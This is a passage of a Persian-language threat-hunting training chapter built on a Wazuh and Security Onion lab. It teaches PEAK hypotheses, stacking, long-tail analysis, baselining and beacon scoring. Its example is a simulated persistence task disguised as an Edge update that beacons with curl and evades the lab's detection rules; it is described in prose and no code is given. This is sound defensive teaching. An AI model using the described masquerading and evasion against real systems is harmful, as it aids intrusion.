# L3-01 : Threat hunting method

> نسخه‌ها و مرجع‌های این فصل : Wazuh 4.14.11 (manager، indexer و dashboard روی 10.10.10.50، همان as-built ‏L1-03)، Security Onion 2.4.211 روی 10.10.10.60 (EOL از 1 اکتبر 2026، baseline ‏lab با تصمیم صریح حفظ شده)، Sysmon 15.21 با schema 4.91 و config ‏sysmon-modular، Windows 11 24H2 (build 26100) روی WS01 و WS02، Windows Server 2022 روی DC01، Zeek داخل SO برای conn و ssl و dns، ‏ANL01 از L2-05 (10.10.10.40) برای تحلیل offline، Python 3.12 روی Ubuntu 24.04، چارچوب PEAK از Splunk SURGe، MITRE ATT&CK v20.1.
> وب‌سرچ در این فصل در دسترس بود. چه چیزی را کجا چک کردم در بخش 10.3 آمده.
> نمونه‌ها ساختگی هستند : همه‌ی event‌ها، alert‌ها، خروجی query‌ها، خروجی اسکریپت‌ها و رکوردهای Zeek برای آموزش ساخته شده‌اند و از lab زنده گرفته نشده‌اند. با هم و با as-built ‏L1-03 سازگارند.
> اسکریپت‌ها و rule‌های این فصل در محیط نوشتن اجرا نشده‌اند. اولین اجرا در lab خودت تست واقعی آن‌هاست. قبل از هر اجرا متن فایل را بخوان.
> زمان‌ها به UTC هستند. وقت تهران UTC+03:30 است، بدون DST.
> تاریخ‌ها : روشن شدن archives دوشنبه 8 مارس 2027، 08:00. کاشتن داده‌ی تمرین چهارشنبه 10 مارس 2027. سه hunt بخش 3 از دوشنبه 15 تا چهارشنبه 17 مارس 2027، روی پنجره‌ی داده‌ی 2027-03-08 08:00 تا 2027-03-15 08:00. سناریوی بخش 4 از پنجشنبه 18 تا دوشنبه 22 مارس 2027.
> پیش‌نیاز : L1-03 (lab)، BASE-01 (Sysmon و rule‌های دیداری 100100 و 100101)، BASE-05 (ریاضی beacon)، L1-02 (archives، level و shadowing)، L1-05 (Hunt در SO)، L1-06 (Pyramid of Pain و ATT&CK)، L1-07 (scheduled task و rule‌های 101725 و 101726)، L2-01 (تحویل به incident response)، L2-05 (ANL01، Zeek خام، RITA و `L2-05-lab-sink.py`). این فصل نصب lab پایه را توضیح نمی‌دهد.
> ابزار تازه : هیچ ابزار تازه‌ای نصب نمی‌شود. Atomic Red Team و Caldera در L3-03 و Velociraptor در L3-04 می‌آیند. شبیه‌سازی این فصل با اسکریپت‌های خود فصل و ابزارهای داخلی ویندوز است.
> فایل‌های همراه در پوشه‌ی `L3-01/` :
> ‏`L3-01-Invoke-HuntSeed.ps1`، `L3-01-Invoke-ScenarioSeed.ps1`، `L3-01-Get-TaskInventory.ps1`، `L3-01-hunt-stack.py`، `L3-01-beacon-hunt.py`، `L3-01-wazuh-rules.xml`، `L3-01-sigma-rules.yml`، `L3-01-ism-archives-lab.json`، `L3-01-hunt-record-template.md`، `L3-01-hunt-backlog.csv`.

## 1. هدف فصل

‏detection فقط چیزی را می‌گیرد که کسی از قبل برایش rule نوشته.
‏hunting برای همان فاصله است : رفتاری که هیچ rule ای برایش نیست، یا rule ای که هست ولی کور است.
در این فصل یاد می‌گیری از یک فرضیه‌ی قابل آزمون شروع کنی، داده‌ی لازم را چک کنی، با stacking و long tail و baseline داده را بشکافی، نتیجه را مستند کنی، و از هر hunt یک detection یا یک گزارش gap بیرون بیاوری.
سه hunt کامل در lab اجرا می‌کنی : persistence با scheduled task از راه stacking، جفت‌های نادر parent و child، و beaconing. بعد رفتارهای یک گزارش نفوذ عمومی تازه را بدون حتی یک IOC در lab شکار می‌کنی.
در کار واقعی این همان خدمت «threat hunt» یا «compromise assessment» است که مشتری می‌خرد، و همان سؤالی که مدیر بعد از هر خبر بزرگ امنیتی می‌پرسد : «ما هم گرفتارش هستیم؟»

## 2. مفاهیم

### 2.1 از یک مثال شروع کنیم : پنج روز بدون alert

چهارشنبه 10 مارس، ساعت 09:12، روی WS02 یک scheduled task ساخته می‌شود.
اسمش `MicrosoftEdgeUpdateTaskMachineHealth` است. شبیه task‌های واقعی Edge.
هر 15 دقیقه یک فایل `.cmd` را از `C:\ProgramData\Microsoft\EdgeUpdate\Health\` اجرا می‌کند.
آن فایل چند ثانیه تا دو دقیقه صبر می‌کند و بعد با `curl.exe` یک درخواست HTTPS به یک نام بیرونی می‌فرستد.

‏Wazuh پنج روز ساکت است.
‏rule ‏101725 فصل L1-07 روی 4698 هست، ولی دنبال `powershell`، `cmd.exe`، `wscript`، `\appdata\` و `\temp\` می‌گردد. این task هیچ‌کدام را در `TaskContent` ندارد.
‏Suricata هم چیزی نمی‌گوید : ترافیک TLS است و هیچ امضای شناخته‌شده‌ای ندارد.

یک junior از این سکوت نتیجه می‌گیرد : «همه چیز سالم است.»
یک hunter می‌پرسد : «اگر مهاجم این‌جا persistence داشت، کجا دیده می‌شد، و من آن‌جا را نگاه کرده‌ام؟»
بخش 3 همین سؤال را سه بار از سه زاویه می‌پرسد، و هر سه بار به همین task می‌رسد.

درس : نبودن alert یعنی هیچ rule ای match نشد. نمی‌گوید هیچ اتفاقی نیفتاد.

### 2.2 hunting و detection چه فرقی دارند

| ویژگی | detection | hunting | investigation | ‏IOC sweep |
|---|---|---|---|---|
| شروع | یک rule ‏fire می‌شود | یک فرضیه، بدون alert | یک alert یا گزارش | فهرست IOC از intel |
| سؤال | «این alert درست است؟» | «اگر X رخ داده بود، کجا و چطور دیده می‌شد؟» | «چه شد، از کی، تا کجا؟» | «این hash یا IP را داریم؟» |
| فرض | تهدید شناخته‌شده است | مهاجم از detection رد شده | حادثه رخ داده | ‏IOC هنوز معتبر است |
| انسان یا ماشین | ماشین می‌یابد، انسان تأیید می‌کند | انسان می‌یابد، ماشین کمک می‌کند | انسان | بیشتر ماشین |
| زمان | پیوسته | دوره‌ای، با scope محدود | تا بسته شدن پرونده | یک بار یا دوره‌ای |
| خروجی | ‏ticket با verdict | ‏hunt record، detection تازه، gap داده، یا یافته | گزارش حادثه | فهرست hit |
| ارزش در Pyramid of Pain | هر سطح | سطح TTP و ابزار | – | پایین هرم |

تعریف کاری این کتاب :
‏threat hunting یعنی جست‌وجوی پیش‌دستانه و انسان‌محور در داده، با یک فرضیه یا پرسش مشخص، برای پیدا کردن فعالیت مخربی که detection‌های فعلی نگرفته‌اند.

سه نکته در این تعریف :

- پیش‌دستانه : قبل از alert. hunt ای که از یک alert شروع شود، investigation است.
- انسان‌محور : اگر یک query را هر شب خودکار اجرا کنی و نتیجه‌اش را به صف بفرستی، دیگر hunt نیست. detection است. این دقیقاً هدف بخش «Act» است.
- ‏IOC sweep ‏hunt نیست، ولی بی‌ارزش هم نیست. سریع و ارزان است. فقط چیزی را می‌گیرد که مهاجم عوض نکرده. L1-06 گفت hash و IP پایین هرم‌اند.

خروجی hunt فقط «پیدا کردن مهاجم» نیست.
یک hunt خوب یکی از این چهار نتیجه را دارد، و هر چهار قابل قبول‌اند :

1. یافته‌ی امنیتی : فعالیت مخرب یا مشکوک، تحویل به incident response.
2. یافته‌ی hygiene : چیزی که مخرب نیست ولی نباید باشد. task فراموش‌شده، حساب سرویس با password قدیمی، ابزار RMM بدون مالک.
3. ‏gap : داده‌ای که برای آزمون فرضیه لازم بود و نبود. خودش یک یافته‌ی جدی است.
4. نتیجه‌ی منفی مستند : «در این داده، در این بازه، با این روش، شاهدی پیدا نشد». با سطح اطمینان.

### 2.3 hunting در کجای SOC است

```mermaid
flowchart LR
  INTEL["intel، گزارش نفوذ،<br/>ATT&CK، حادثه‌ی قبلی"] --> H["hunt<br/>(Tier 3)"]
  GAP["gap پوشش<br/>(L3-03 و L3-08)"] --> H
  H -->|"یافته"| IR["incident response<br/>(L2-01)"]
  H -->|"الگوی تکرارپذیر"| DE["detection engineering<br/>(L3-02)"]
  H -->|"داده نبود"| ENG["مهندسی log source<br/>(L3-08)"]
  DE --> Q["صف alert<br/>(Tier 1 و 2)"]
  IR -->|"lessons learned"| INTEL
  Q -->|"FP و رفتار عادی"| H
```

‏hunter یک چرخه را می‌بندد : از intel و gap‌ها ورودی می‌گیرد و detection، یافته و درخواست داده تحویل می‌دهد.
اگر hunt‌های تیم هیچ‌وقت به detection تبدیل نمی‌شوند، تیم دارد یک کار را هر ماه از نو انجام می‌دهد.

‏Hunting Maturity Model ‏(HMM)، از David Bianco در Sqrrl، بلوغ را از HMM0 تا HMM4 می‌سنجد :

| سطح | نام | یعنی |
|---|---|---|
| HMM0 | ‏Initial | فقط alert خودکار. hunt نیست |
| HMM1 | ‏Minimal | ‏IOC sweep با intel |
| HMM2 | ‏Procedural | ‏hunt با روش‌های آماده‌ی دیگران |
| HMM3 | ‏Innovative | روش و تحلیل خود تیم |
| HMM4 | ‏Leading | ‏hunt‌های موفق به‌طور سیستماتیک خودکار می‌شوند |

این فصل تو را از HMM1 به HMM3 می‌برد. HMM4 یعنی بخش 2.12 و فصل L3-02.

مدل‌های دیگری هم هستند : Hunting Loop ‏Sqrrl، و TaHiTI که بخش مالی هلند ساخت. PEAK جدیدتر است و Hunting Loop را در خودش دارد. این فصل PEAK را استفاده می‌کند.

### 2.4 فرضیه از کجا می‌آید

فرضیه‌ی بد : «ببینیم چیز مشکوکی هست؟»
قابل رد نیست، scope ندارد، و هیچ‌وقت تمام نمی‌شود.

فرضیه‌ی خوب : «اگر مهاجمی روی workstation‌ها با scheduled task ‏persistence ساخته باشد، task ای را می‌بینیم که روی تعداد کمی host هست، بعد از ساخت lab ثبت شده، و action آن از مسیری قابل نوشتن برای کاربر اجرا می‌شود.»
قابل آزمون است، داده‌اش معلوم است، و اگر چیزی پیدا نشد، می‌دانی چه چیزی را رد کرده‌ای.

#### منبع‌های فرضیه

| منبع | مثال در این lab | قوت | ضعف |
|---|---|---|---|
| ‏intel و گزارش نفوذ | گزارش Akira در بخش 4 | واقعی، با اولویت روشن | گزارش درباره‌ی محیط دیگری است |
| ‏ATT&CK | ‏T1053.005 روی workstation‌ها | ساختار، پوشش قابل اندازه‌گیری | بدون اولویت، همه چیز مهم به نظر می‌رسد |
| ‏anomaly و baseline | جفت parent و child که فقط روی یک host هست | چیزی را پیدا می‌کند که کسی دنبالش نبود | نویز زیاد، باید normal را بشناسی |
| ‏crown jewels | ‏DC01 و حساب‌های Tier 0 | تمرکز روی آسیب واقعی | باید بدانی crown jewel مشتری کدام است |
| حادثه‌ی قبلی | ‏INC-2027-001 ریشه‌ی ورود را پیدا نکرد (L2-07) | دقیقاً محیط خودت | فقط گذشته را می‌بیند |
| ‏gap پوشش | تکنیکی که در Navigator قرمز است (L3-03) | مستقیم به detection می‌رسد | ‏coverage map باید وجود داشته باشد |
| تغییر محیط | ‏RMM تازه، VPN تازه، ادغام شرکت | ریسک تازه را زود می‌بیند | به ارتباط با تیم IT نیاز دارد |
| ‏FP‌ها و رفتار عجیب صف | ‏rule ای که همیشه روی یک host نویز دارد | داده‌ی آماده | ممکن است فقط tuning باشد |

#### crown jewels در این lab

‏crown jewel یعنی دارایی‌ای که از دست رفتنش کسب‌وکار را متوقف می‌کند.
در یک مشتری واقعی از مدیر می‌پرسی : «اگر فردا فقط یک سیستم را بتوانی نجات بدهی، کدام است؟»
در این lab :

- ‏DC01 و هر حساب Tier 0 ‏(t0.admin، Administrator، krbtgt).
- ‏EX01، صندوق‌های مدیر (L1-04).
- ‏Wazuh و so01 : اگر مهاجم آن‌ها را بگیرد، چشم تو را بسته.

فرضیه‌ی crown jewel از دارایی شروع می‌کند و عقب می‌رود : «چه کسی، از کجا، با چه حسابی به DC01 ‏logon تعاملی کرد که در فهرست admin‌های مجاز نیست؟»

#### ساختار ABLE

‏PEAK برای نوشتن فرضیه ABLE را پیشنهاد می‌کند :

| جزء | معنی | مثال hunt اول |
|---|---|---|
| ‏Actor | چه کسی، اگر مهم است. اختیاری | هر مهاجم با دسترسی admin محلی |
| ‏Behavior | رفتار، با ID ‏ATT&CK | ‏T1053.005 به‌علاوه‌ی T1036.004 (اسم شبیه vendor) |
| ‏Location | کجا در محیط | ‏WS01 و WS02، و برای مقایسه DC01 |
| ‏Evidence | چه داده‌ای و چه شکلی | ‏inventory زنده‌ی task‌ها، 4698 در archives، TaskScheduler 200 |

قاعده : اگر نمی‌توانی ستون Evidence را پر کنی، فرضیه هنوز آماده نیست. یا داده را پیدا کن، یا خود نبودنش را به‌عنوان gap ثبت کن.

### 2.5 چارچوب PEAK

‏PEAK را تیم SURGe در Splunk در سال 2023 معرفی کرد. نامش از Prepare، Execute و Act with Knowledge می‌آید.
خود Splunk آن را مستقل از vendor و ابزار معرفی می‌کند. در این فصل با Wazuh و Security Onion اجرایش می‌کنیم.

```mermaid
flowchart LR
  subgraph P["Prepare"]
    P1["انتخاب موضوع"] --> P2["تحقیق"] --> P3["فرضیه با ABLE"] --> P4["داده و scope"]
  end
  subgraph E["Execute"]
    E1["جمع‌آوری داده"] --> E2["پیش‌پردازش و normalize"] --> E3["تحلیل"] --> E4["پالایش و pivot"]
    E4 -.->|"فرضیه‌ی تازه"| E3
  end
  subgraph A["Act"]
    A1["نگه‌داری hunt"] --> A2["مستندسازی"] --> A3["detection"] --> A4["گزارش و ارتباط"]
  end
  P --> E --> A
  K["Knowledge<br/>intel، شناخت محیط، hunt‌های قبلی"] -.-> P
  K -.-> E
  K -.-> A
  A -.->|"ایده‌ی hunt بعدی"| P
  E -.->|"یافته‌ی جدی"| IR["incident response"]
```

‏Knowledge یک مرحله‌ی جدا نیست. در هر سه مرحله حضور دارد : intel درباره‌ی مهاجم، شناخت محیط (چه کسی admin است، چه نرم‌افزاری مجاز است)، و نتیجه‌ی hunt‌های قبلی.

#### سه نوع hunt در PEAK

| نوع | شروع از | روش تحلیل غالب | در این فصل |
|---|---|---|---|
| ‏hypothesis-driven | یک فرضیه‌ی مشخص درباره‌ی یک رفتار | ‏query هدفمند، stacking روی یک artifact | ‏hunt 1 ‏(H-2027-001)، scheduled task |
| ‏baseline (exploratory data analysis) | یک منبع داده، بدون فرضیه‌ی تنگ | ساخت تعریف normal، پیدا کردن outlier | ‏hunt 2 ‏(H-2027-002)، جفت parent و child |
| ‏model-assisted ‏(M-ATH) | یک مدل آماری یا ML که کاندید پیدا می‌کند | امتیازدهی و بررسی کاندیدها | ‏hunt 3 ‏(H-2027-003)، beaconing |

هر سه نوع همان سه مرحله را دارند. تفاوت در نقطه‌ی شروع Execute است.
در baseline hunt بخشی از کار ساخت «data dictionary» است : هر field چه معنی‌ای دارد و مقدار عادی‌اش چیست. بدون آن outlier را از نویز جدا نمی‌کنی.

#### هر مرحله در عمل

| مرحله | گام | سؤالی که جواب می‌دهی | خروجی |
|---|---|---|---|
| ‏Prepare | موضوع | چرا این hunt، چرا الان؟ | یک خط در backlog با اولویت |
| ‏Prepare | تحقیق | تکنیک چطور کار می‌کند و چه ردی می‌گذارد؟ | فهرست artifact و event |
| ‏Prepare | فرضیه | ‏ABLE چیست؟ | یک جمله‌ی قابل رد |
| ‏Prepare | داده و scope | داده هست؟ کامل است؟ چه بازه‌ای، چه host‌هایی؟ معیار پایان چیست؟ | جدول data readiness، scope و time box |
| ‏Execute | جمع‌آوری | ‏query یا collection | داده‌ی خام با hash، در پوشه‌ی hunt |
| ‏Execute | پیش‌پردازش | چه چیزی باید normalize شود؟ | داده‌ی تمیز و قابل stack |
| ‏Execute | تحلیل | ‏outlier کجاست؟ | فهرست کاندید |
| ‏Execute | پالایش | کاندید عادی است یا نه؟ pivot به کجا؟ | ‏verdict هر کاندید |
| ‏Act | نگه‌داری | می‌شود hunt را دوباره اجرا کرد؟ | ‏query‌ها، اسکریپت‌ها و داده در repo |
| ‏Act | مستند | چه شد، با چه اطمینانی؟ | ‏hunt record |
| ‏Act | detection | چه چیزی از این hunt خودکار می‌شود؟ | ‏rule، analytic زمان‌بندی‌شده، یا «هیچ، به این دلیل» |
| ‏Act | ارتباط | چه کسی باید بداند؟ | خلاصه برای مدیر، ticket برای IT، تحویل به IR |

‏time box : هر hunt سقف زمانی دارد. در این فصل هر hunt یک روز کاری است.
‏hunt بی‌سقف تبدیل می‌شود به «یک هفته در داده گم شدن». اگر سقف تمام شد و نتیجه نیامد، همان را ثبت کن و تصمیم بگیر ادامه می‌دهی یا نه.

### 2.6 نیاز داده : قبل از query، داده را ثابت کن

بیشترین وقت hunter صرف این می‌شود که بفهمد داده‌ای که فکر می‌کند دارد، واقعاً دارد یا نه.
پنج سؤال قبل از هر hunt :

1. ‏event تولید می‌شود؟ audit policy، config ‏Sysmon، و منطق exclude.
2. جمع‌آوری می‌شود؟ agent.conf گروه، channel، WEF.
3. ‏index می‌شود؟ در Wazuh یعنی level و archives.
4. در بازه‌ی hunt هست؟ retention و «شروع واقعی telemetry» در as-built.
5. ‏field لازم پر است؟ مثلاً command line در 4688، `ParentCommandLine` در Sysmon 1.

#### تله‌ی بزرگ Wazuh : alerts همه‌ی داده نیست

‏L1-02 گفت Wazuh فقط event ای را در `wazuh-alerts-*` می‌گذارد که rule نهایی‌اش حداقل level 3 داشته باشد (`log_alert_level` برابر 3).
در lab، rule‌های دیداری BASE-01 ‏(100100 برای Sysmon 1 و 100101 برای 4688) همه‌ی process creation‌ها را به level 3 می‌برند.
پس طبیعی است فکر کنی همه‌ی Sysmon 1‌ها در alerts هستند.

این درست نیست. یک مثال مشخص :
در ruleset ‏4.14.11، rule ‏61618 هر Sysmon 1 با image ‏`svchost.exe` را زودتر از 61603 می‌گیرد. فرزندش 61619 وقتی parent ‏`services.exe` باشد event را به level 0 برمی‌گرداند (فایل BASE-01، سربرگ).
یعنی رایج‌ترین جفت ویندوز، `services.exe` به `svchost.exe`، در alerts ‏**نیست**.
هر فرزند level 0 دیگری از 61603 هم همین کار را می‌کند.
نتیجه : stacking روی `wazuh-alerts-*` یک نمونه‌ی **جهت‌دار** است. جفت‌های عادی کم‌شمار به نظر می‌رسند و تو long tail را اشتباه می‌خوانی.

راه درست برای hunt روی event خام : archives.
‏`logall_json` روی manager همه‌ی event‌ها را در `archives.json` می‌نویسد، و Filebeat با `archives: enabled: true` آن‌ها را در `wazuh-archives-4.x-<date>` ‏index می‌کند.
هزینه دارد : در طراحی L3-08 archives چهار تا پنج برابر حجم alerts بود، و داده‌ی شخصی بیشتری دارد (هر command line، هر logon).
تصمیم این فصل : archives از 2027-03-08 08:00 برای پنجره‌ی hunt روشن می‌شود و با یک ISM policy بعد از 21 روز پاک می‌شود. بخش 3.2.

#### جدول data readiness این فصل

| ‏hunt | داده | کجا | شروع واقعی | چک |
|---|---|---|---|---|
| ‏H-2027-001 | ‏inventory زنده‌ی scheduled task | ‏PowerShell روی هر host | لحظه‌ی collection | تعداد task هر host در CSV |
| ‏H-2027-001 | ‏Security 4698، 4699، 4702 | ‏wazuh-archives | 2027-03-08 08:00 | ‏query بخش 3.2 |
| ‏H-2027-001 و 003 | ‏TaskScheduler/Operational ‏106، 129، 200، 201 | ‏wazuh-archives | 2027-03-08 08:00 | گروه `windows` این channel را دارد (L1-03 بخش 2.5) |
| ‏H-2027-002 | ‏Sysmon 1 با ParentImage و ParentCommandLine | ‏wazuh-archives | 2027-03-08 08:00 | تعداد event روزانه برای هر سه host |
| ‏H-2027-003 | ‏Zeek conn، ssl، dns | ‏so01، Hunt و `/nsm/zeek/logs` | ‏2026-12-05 09:55 (as-built) | ‏Hunt روی `event.dataset:conn` در پنجره |
| ‏H-2027-003 | ‏Sysmon 22 (DNS query با process) | ‏wazuh-archives | 2027-03-08 08:00 | ‏sysmon-modular بیشتر query‌ها را log می‌کند، با exclude برای دامنه‌های پرتکرار |

‏EX01 ‏(L1-04) در hunt‌های Sysmon این فصل نیست.
فرض این فصل : EX01 در OU‌هایی که GPO ‏`L1-03-Sysmon-Deploy` به آن‌ها link است نیست. اگر در lab تو هست، با `agent.name:EX01 and data.win.system.providerName:"Microsoft-Windows-Sysmon"` چک کن و آن را به population سرورها اضافه کن.

#### نبودن شاهد، شاهدِ نبودن نیست

اگر query خالی برگشت، اول بپرس : «اگر رفتار رخ داده بود، این query آن را می‌دید؟»
تنها راه جواب دادن یک تست مثبت است : رفتار را در lab بساز و ببین query آن را می‌گیرد.
در این فصل کاشتن داده (بخش 3.2) همین نقش را دارد. در محیط مشتری، همین کار را با Atomic Red Team روی یک host تست انجام می‌دهی (L3-03).

### 2.7 stacking و frequency analysis

‏stacking یعنی شمردن یک ویژگی روی یک population و مرتب کردن بر اساس تعداد.
همان `sort | uniq -c | sort -n` لینوکس است، روی داده‌ی امنیتی.

یک مثال کوچک. action ‏task‌ها روی سه host :

| ‏action ‏(normalize شده) | ‏DC01 | ‏WS01 | ‏WS02 | ‏prevalence |
|---|---|---|---|---|
| ‏`%windir%\system32\defrag.exe -c -h -o -$` | بله | بله | بله | 3 |
| ‏`%windir%\system32\sc.exe start w32time task_started` | بله | بله | بله | 3 |
| ‏`%localappdata%\microsoft\onedrive\onedrivestandaloneupdater.exe /reporting` | نه | بله | بله | 2 |
| ‏`c:\windows\system32\defrag.exe c: /a` | نه | بله | نه | 1 |
| ‏`c:\programdata\microsoft\edgeupdate\health\edgehealth.cmd` | نه | نه | بله | 1 |

دو ردیف آخر long tail هستند. یکی کار admin است، یکی کاشته‌شده. stacking نمی‌گوید کدام بد است. فقط می‌گوید کدام را اول نگاه کنی.

#### prevalence در برابر volume

دو عدد متفاوت را می‌شود شمرد :

- ‏prevalence : روی چند host یا چند کاربر دیده شده.
- ‏volume : چند بار رخ داده.

‏task کاشته‌شده‌ی WS02 در پنج روز 474 بار اجرا شده. با volume، جزو پرتکرارهاست.
با prevalence، روی 1 host از 3 است.
برای persistence و ابزار مهاجم، prevalence تقریباً همیشه عدد درست است. volume برای beacon و brute force معنی دارد.

#### normalization

بدون normalize، همه چیز یکتا به نظر می‌رسد :

| قبل | بعد | چه چیزی را حذف کرد |
|---|---|---|
| `C:\Users\m.ahmadi\AppData\Local\Microsoft\OneDrive\...` | `%userprofile%\appdata\local\microsoft\onedrive\...` | نام کاربر |
| `OneDrive Reporting Task-S-1-5-21-1004336348-1177238915-682003330-1141` | `onedrive reporting task-<sid>` | ‏SID |
| `...\MicrosoftEdgeUpdateTaskMachineCore{2E1A7D4B-...}` | `...\microsoftedgeupdatetaskmachinecore{<guid>}` | ‏GUID |
| `C:\Program Files\Microsoft\Edge\Application\131.0.2903.70\...` | `...\edge\application\<ver>\...` | نسخه |
| `C:\Windows\Temp\AB12CD34.tmp` | `c:\windows\temp\<rand>.tmp` | نام تصادفی |
| حروف بزرگ و کوچک | همه کوچک | ‏`CmD.eXe` و `cmd.exe` یکی شوند |

‏normalize بیش از حد هم خطرناک است.
اگر `<rand>` را روی هر نام هشت‌حرفی بزنی، `edgehealth.cmd` و `defrag.exe` هم یکی می‌شوند.
قاعده : هر regex ‏normalization را با چند نمونه‌ی واقعی تست کن و فهرستش را در hunt record بنویس. اسکریپت `L3-01-hunt-stack.py` فهرست regex‌هایش را با `--show-rules` چاپ می‌کند.

#### peer group

‏stack روی population ناهمگن دروغ می‌گوید.
‏DC01 یک Windows Server 2022 با نقش AD است و ده‌ها task مخصوص خودش دارد. در stack کنار WS01 و WS02، همه‌ی آن‌ها prevalence 1 می‌گیرند.
پس جدا stack کن : workstation‌ها با هم، سرورها با هم، DC‌ها با هم.
در مشتری با 500 workstation، peer group دقیق‌تر هم می‌شود : لپ‌تاپ فروش، workstation مالی، سرورهای IIS.

#### ترکیب dimension‌ها

یک dimension تنها کم است.
‏`svchost.exe` به `defrag.exe` روی هر سه host هست، چون task پیش‌فرض `ScheduledDefrag` آن را اجرا می‌کند. task ‏admin روی WS01 هم همین جفت را می‌سازد.
اگر فقط image را stack کنی، task تازه پشت task پیش‌فرض پنهان است.
با `ParentImage + Image + CommandLine` ‏(normalize شده) جدا می‌شود.
هر dimension اضافه، long tail را بلندتر می‌کند. تعادل را با آزمون پیدا کن : از کم شروع کن و dimension اضافه کن تا کاندیدها قابل بررسی شوند.

### 2.8 long tail analysis

اگر نتیجه‌ی stacking را روی نمودار بکشی، چند مقدار پرتکرار در سر نمودار و تعداد زیادی مقدار کم‌تکرار در دم آن است.
‏long tail analysis، یا least frequency of occurrence، یعنی از دم شروع کنی.
منطقش : مهاجم یکی است و روی چند host کار می‌کند. نرم‌افزار سازمان روی همه است.

‏long tail سه دام دارد :

| دام | یعنی | راه مقابله |
|---|---|---|
| دم پر از چیزهای بی‌خطر | ‏admin، نرم‌افزار تخصصی یک واحد، ابزار تست | ‏allowlist با دلیل و تاریخ انقضا، change ticket |
| مهاجم در سر نمودار | ‏LOLBin‌ها، ‏`svchost.exe`، نام task شبیه vendor | ‏stack روی ترکیب field‌ها، نه یک field |
| ‏population کوچک | ‏1 از 2 هیچ معنی آماری ندارد | ‏baseline زمانی (بخش 2.9)، مقایسه با image تمیز |

یک الگوی کم‌استفاده : «دم معکوس».
به‌جای «چه چیزی فقط روی یک host هست»، بپرس «چه چیزی روی همه هست جز یکی».
‏task ‏Defender scan که فقط روی WS02 نیست، یا سرویس Sysmon که روی یک host متوقف است. این‌ها ردپای Defense Impairment ‏(TA0112) هستند و در دم عادی دیده نمی‌شوند.

یک نکته‌ی فنی که در Wazuh مهم است :
‏terms aggregation در OpenSearch با ترتیب صعودی (کمترین تعداد اول) دقیق نیست. هر shard فقط چند مقدار برتر خودش را برمی‌گرداند و مقدار نادر ممکن است اصلاً نیاید.
برای long tail دقیق از composite aggregation با صفحه‌بندی استفاده کن و مرتب‌سازی را بیرون از indexer انجام بده. اسکریپت این فصل همین کار را می‌کند (بخش 3.4).

### 2.9 baselining

‏baseline یعنی تعریف صریح «عادی»، تا بشود «غیرعادی» را اندازه گرفت.
سه نوع baseline :

| نوع | سؤال | مثال |
|---|---|---|
| ‏peer | این host با هم‌گروه‌هایش فرق دارد؟ | ‏WS02 در برابر WS01 |
| زمانی | این host با گذشته‌ی خودش فرق دارد؟ | ‏task‌هایی که بعد از 2026-12-05 (ساخت lab) ثبت شده‌اند |
| ‏entity | این کاربر یا حساب طبق الگوی خودش رفتار می‌کند؟ | ‏it.admin معمولاً فقط ساعت کاری logon می‌کند |

دو روش ساخت :

- ‏snapshot : وضعیت یک لحظه، مثل فهرست task‌ها یا سرویس‌ها. سریع است. برای persistence خوب است.
- رفتاری : توزیع در طول زمان، مثل تعداد process در ساعت یا مقصدهای شبکه در روز. برای beacon و lateral movement خوب است.

قاعده‌های baseline رفتاری :

- طول : حداقل یک هفته‌ی کامل. ترافیک دوشنبه با جمعه فرق دارد. در یک مشتری واقعی دو تا چهار هفته.
- فصل : patch Tuesday ماکروسافت (سه‌شنبه‌ی دوم هر ماه)، پایان ماه مالی، backup هفتگی.
- ‏drift : baseline کهنه می‌شود. نرم‌افزار تازه، کاربر تازه. تاریخ اعتبار بگذار.
- مسمومیت : اگر مهاجم قبل از ساخت baseline داخل بوده، رفتارش «عادی» ثبت می‌شود.

در این lab یک baseline زمانی مجانی داری : snapshot ‏`base_20261205` و تاریخ ساخت lab.
هر چیزی که «بعد از 2026-12-05 ثبت شده و روی همه‌ی هم‌گروه‌ها نیست» کاندید است.
‏inventory این فصل برای هر task تاریخ ساخت فایل XML در `C:\Windows\System32\Tasks\` را هم می‌خواند. این همان first seen است.

### 2.10 beaconing در یک نگاه

‏BASE-05 ریاضی beacon را گفت و L2-05 ‏RITA را اجرا کرد. این‌جا فقط چیزی را که hunt لازم دارد مرور می‌کنم.

‏beacon یعنی implant در فاصله‌های تقریباً منظم با C2 تماس می‌گیرد : «کاری برای من هست؟»
چهار ویژگی آن را از ترافیک عادی جدا می‌کند :

| ویژگی | سنجه | beacon | ترافیک انسانی |
|---|---|---|---|
| نظم فاصله | ‏median و MAD فاصله‌ها، و نسبت MAD به median | نسبت کوچک، حتی با jitter | پراکنده |
| اندازه‌ی ثابت | سهم اتصال‌هایی که اندازه‌شان نزدیک median است | بالا، چون جواب «کاری نیست» همیشه یک اندازه است | متغیر |
| پوشش زمانی | چند ساعت از بازه حداقل یک اتصال دارد | شب و روز | ساعت کاری |
| ‏prevalence مقصد | چند host به همین مقصد وصل شده‌اند | معمولاً یکی یا چند | ‏CDN و سرویس‌های عمومی را همه دارند |

چرا MAD و نه انحراف معیار؟
یک reboot یا یک خواب لپ‌تاپ یک فاصله‌ی خیلی بلند می‌سازد و انحراف معیار را منفجر می‌کند. MAD ‏(median absolute deviation) به این outlier‌ها حساس نیست.

‏jitter یعنی implant عمداً فاصله را تصادفی می‌کند، مثلاً 15 دقیقه ± 20 درصد.
‏jitter نظم را کم می‌کند، ولی آن را حذف نمی‌کند : median همان می‌ماند و MAD هنوز نسبت به median کوچک است.

‏false positive‌های کلاسیک beacon : NTP، heartbeat ‏agent‌های امنیتی و مدیریتی، به‌روزرسانی آنتی‌ویروس، telemetry سیستم‌عامل، polling ‏mail client.
در lab اینترنت نیست، پس FP‌ها داخلی‌اند : chrony، refresh ‏GPO، Kerberos.
قاعده‌ی عملی : beacon «کامل» معمولاً ماشین است، نه مهاجم. امتیاز بالا یعنی «نگاه کن»، نه «escalate کن».

### 2.11 مستندسازی hunt

‏hunt ای که مستند نشده، دو بار انجام می‌شود.
و hunt منفی‌ای که مستند نشده، شش ماه بعد قابل دفاع نیست : «چطور می‌دانی چیزی نبود؟»

هر hunt یک ID دارد : `H-<year>-<seq>`. hunt‌های این فصل H-2027-001 تا H-2027-008 هستند.
قالب کامل در `L3-01-hunt-record-template.md` است. حداقل field‌ها :

| بخش | محتوا |
|---|---|
| شناسنامه | ‏ID، hunter، تاریخ، time box، نوع PEAK |
| انگیزه | چرا این hunt، منبع فرضیه |
| فرضیه | جمله‌ی ABLE |
| ‏ATT&CK | ‏ID تکنیک‌ها با نسخه |
| داده | منبع، بازه، host‌ها، کیفیت، gap‌ها |
| روش | ‏query‌ها و اسکریپت‌ها، دقیقاً همان که اجرا شد، با regex‌های normalization |
| نتیجه | کاندیدها، verdict هر کدام، شاهد |
